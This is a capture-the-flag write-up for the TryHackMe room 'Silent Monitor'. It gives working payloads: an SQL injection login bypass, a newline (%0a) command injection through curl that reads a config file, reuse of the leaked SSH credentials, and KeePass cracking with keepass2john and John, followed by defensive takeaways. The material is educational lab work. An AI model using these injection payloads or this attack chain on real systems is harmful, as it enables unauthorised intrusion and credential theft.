# TryHackMe — Silent Monitor Writeup

## Overview

A web application penetration test involving directory enumeration, a SQL injection login bypass, OS command injection via newline handling in a network diagnostic tool, credential disclosure through a leaked config file, an SSH foothold, and finally cracking a KeePass credential vault to recover the root password.

- **Room:** Silent Monitor (CorpNet NOC)
- **Difficulty:** Medium
- **Target services:** SSH (22), Flask/Werkzeug web app (5050)

---

## Step 1: Reconnaissance — Port & Directory Enumeration

Standard service scan to map the attack surface:

```bash
nmap -sC -sV <TARGET_IP>
```

Two services were exposed:

|Port|Service|Version|Notes|
|---|---|---|---|
|22|SSH|OpenSSH 8.9p1 (Ubuntu)|Password + publickey auth allowed|
|5050|HTTP|Werkzeug 2.0.2 / Python 3.10.12|Flask app — "CorpNet — Network Operations Centre"|

The web app on 5050 was the clear main target. Directory enumeration against it:

```bash
gobuster dir -u http://<TARGET_IP>:5050 \
  -w /usr/share/wordlists/SecLists/Discovery/Web-Content/common.txt \
  -x php,html,txt,bak,zip
```

This surfaced a single interesting endpoint:

```
/internal   (Status: 200)
```

`/internal` was an internal management login page.

> **Dead end checked:** Because the server was Werkzeug, the Flask debug console was tested at `/console` — it returned a custom 404, confirming the debugger was disabled. No `werkzeug_debug_rce` path here.

---

## Step 2: SQL Injection — Login Bypass

The `/internal` login form was tested with a classic authentication-bypass payload in **both** the username and password fields:

```
' OR '1'='1'--
```

This logged straight into the dashboard, confirming the login query was vulnerable.

### Why This Works

Reviewing the application source later (recovered in Step 3) confirmed the login built its SQL query with raw string interpolation and no parameterisation:

```python
query = (
    "SELECT id, username, role FROM users "
    "WHERE username = '%s' AND password = '%s'"
) % (username, pw_hash)
```

A blocklist filter existed, but it only rejected a handful of keywords (`union select`, `drop table`, `insert into`, `xp_cmdshell`). A simple `' OR '1'='1'--` slipped through untouched.

Once authenticated, the Flask session cookie decoded to reveal the logged-in identity:

```
{"role":"operator","user":"netops"}
```

---

## Step 3: OS Command Injection — Remote Code Execution

The dashboard contained a **network health check** feature — a text box that pinged a user-supplied host. The input was placed directly into a shell command:

```python
subprocess.Popen("ping -c 2 -W 1 " + target, shell=True, ...)
```

### Bypassing the Input Filter

Standard command separators were blocked by a regex filter:

```python
PING_BLOCK_RE = re.compile(r"[;|`$&]")
```

|Payload|Result|
|---|---|
|`127.0.0.1; id`|Rejected — `;` blocked|
|`127.0.0.1 && id`|Rejected — `&` blocked|
|`127.0.0.1 \| id`|Rejected — `\|` blocked|
|`127.0.0.1$(id)`|Rejected — `$` blocked|

The filter blocked those metacharacters but **did not block the newline character** (`\n` / `%0a`). Because the command ran through a shell (`shell=True`), a newline in the input started a brand-new command line.

The request had to be sent as a raw HTTP POST (a newline typed into the browser field is just literal text). The real endpoint and field name were confirmed from the request in DevTools:

- **Endpoint:** `POST /internal/health`
- **Field:** `target`

### Confirming RCE + Reading a Config File

```bash
curl 'http://<TARGET_IP>:5050/internal/health' \
  -H 'Cookie: session=<VALID_SESSION_COOKIE>' \
  --data 'target=127.0.0.1%0acat secret.config'
```

The `%0a` was decoded server-side into a real newline, breaking out of the `ping` command. The response leaked the application's config file:

```ini
[database]
path    = /opt/netops/netops.db
[backup_agent]
run_as   = sysadmin
password = S3cur3Backup$Acc3ss!
[smtp]
host = 127.0.0.1
...
```

The web app runs as `www-data`, but the config exposed a **service account password for `sysadmin`**.

---

## Step 4: SSH Foothold — sysadmin

Since SSH allowed password authentication, the leaked credentials were reused directly:

```bash
ssh sysadmin@<TARGET_IP>
# password: S3cur3Backup$Acc3ss!
```

This granted an interactive shell as `sysadmin` (host `tryhackme-2204`) — and the **user flag** in the home directory.

### Enumeration as sysadmin

Checking running processes and listening ports:

```bash
ps aux | grep -iE 'python|flask'
ss -ltnp
```

- The web app (`/opt/netops/app.py`) ran as `www-data`.
- The `/opt/netops` directory was locked to `root` + `www-data` (`drwxrwx---`), so `sysadmin` could **not** read the source directly — but the Step 3 command injection (running as `www-data`) could, and was used to pull `app.py` for analysis.
- No hidden localhost service was listening — the "secret dashboard" framing in the room description was flavour, not a separate service.

The real prize was found in `sysadmin`'s home directory:

```bash
sysadmin@tryhackme-2204:~/backups$ ls
README.txt   infrastructure.kdbx
```

`infrastructure.kdbx` — a **KeePass credential database**, described by the README as a confidential export of infrastructure credentials.

---

## Step 5: Cracking the KeePass Vault — Escalation to Root

The KeePass database was transferred to the attacker machine, converted to a crackable hash, and cracked with a wordlist:

```bash
# transfer the vault off the box
scp sysadmin@<TARGET_IP>:~/backups/infrastructure.kdbx .

# convert the .kdbx into a hash John can crack
keepass2john infrastructure.kdbx > hash.txt

# crack the master password with rockyou
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

> **What `keepass2john` does:** it extracts the encrypted master-key verifier from the `.kdbx` file and prints it in John's hash format. The `> hash.txt` simply redirects that output into a file for John to read. It does not crack anything itself — it only prepares the input.

With the master password recovered, the vault was opened and the **root account password** was read from an entry inside it:

```
root : S3cur3P4ss0nK33p4ss
```

Switching to root:

```bash
su root
# password: S3cur3P4ss0nK33p4ss
```

### Reading the Root Flag

```bash
cat /root/root.txt
```

**Flag:** `THM{KDBx_V4ul7_H4s_b33n_cr4ck3d_0peN}`

---

## Exploitation Chain

```
Directory enumeration (/internal login)
    ↓
SQL injection login bypass (' OR '1'='1'--)
    ↓
Command injection via newline (%0a) on /internal/health
    ↓
Remote code execution as www-data
    ↓
Config file disclosure (sysadmin service password)
    ↓
SSH foothold as sysadmin  →  user flag
    ↓
KeePass vault discovered in ~/backups
    ↓
Master password cracked (keepass2john + John)
    ↓
Root password recovered from vault  →  su root  →  root flag
```

---

## Vulnerability Summary

|Vulnerability|Location|Impact|
|---|---|---|
|SQL injection (unparameterised query)|`/internal` login|Authentication bypass|
|OS command injection (newline not filtered)|`/internal/health` ping tool|RCE as www-data|
|Sensitive data in config file|App config readable via RCE|sysadmin password disclosed|
|Credential reuse|SSH|Foothold as sysadmin|
|Weak KeePass master password|`~/backups/infrastructure.kdbx`|Root password disclosed|

---

## Key Takeaways

- **Blocklist filters are fragile.** The ping tool blocked `;`, `|`, `` ` ``, `$`, and `&`, but forgot the newline character. A single missed separator (`%0a`) was enough for full command injection. Allow-list validation (only permit valid hostname/IP characters) would have closed this.
- **Browser field vs. raw request.** A newline payload typed into a web form is sent as literal text. To inject a real newline byte you must send the raw HTTP request (curl / Burp) so `%0a` is decoded server-side.
- **Never store plaintext credentials in config files** that application code can read — especially service-account passwords for more privileged users. RCE as a low-privilege web user turned into an SSH foothold purely from one leaked config.
- **Use `yaml.safe_load` / parameterised queries.** The SQL injection existed only because the query was built by string interpolation with a keyword blocklist instead of prepared statements.
- **Credential vaults are only as strong as their master password.** A KeePass database is excellent security practice — but a rockyou-crackable master password made the entire vault (and root) trivially recoverable. Crack vaults you find; defenders should enforce long, random master passwords.
- **Room narrative ≠ objective.** The "secret dashboard" story was flavour. Enumeration (`ss -ltnp`, reading `app.py`) confirmed there was no hidden service, keeping the effort focused on the real path: crack the vault.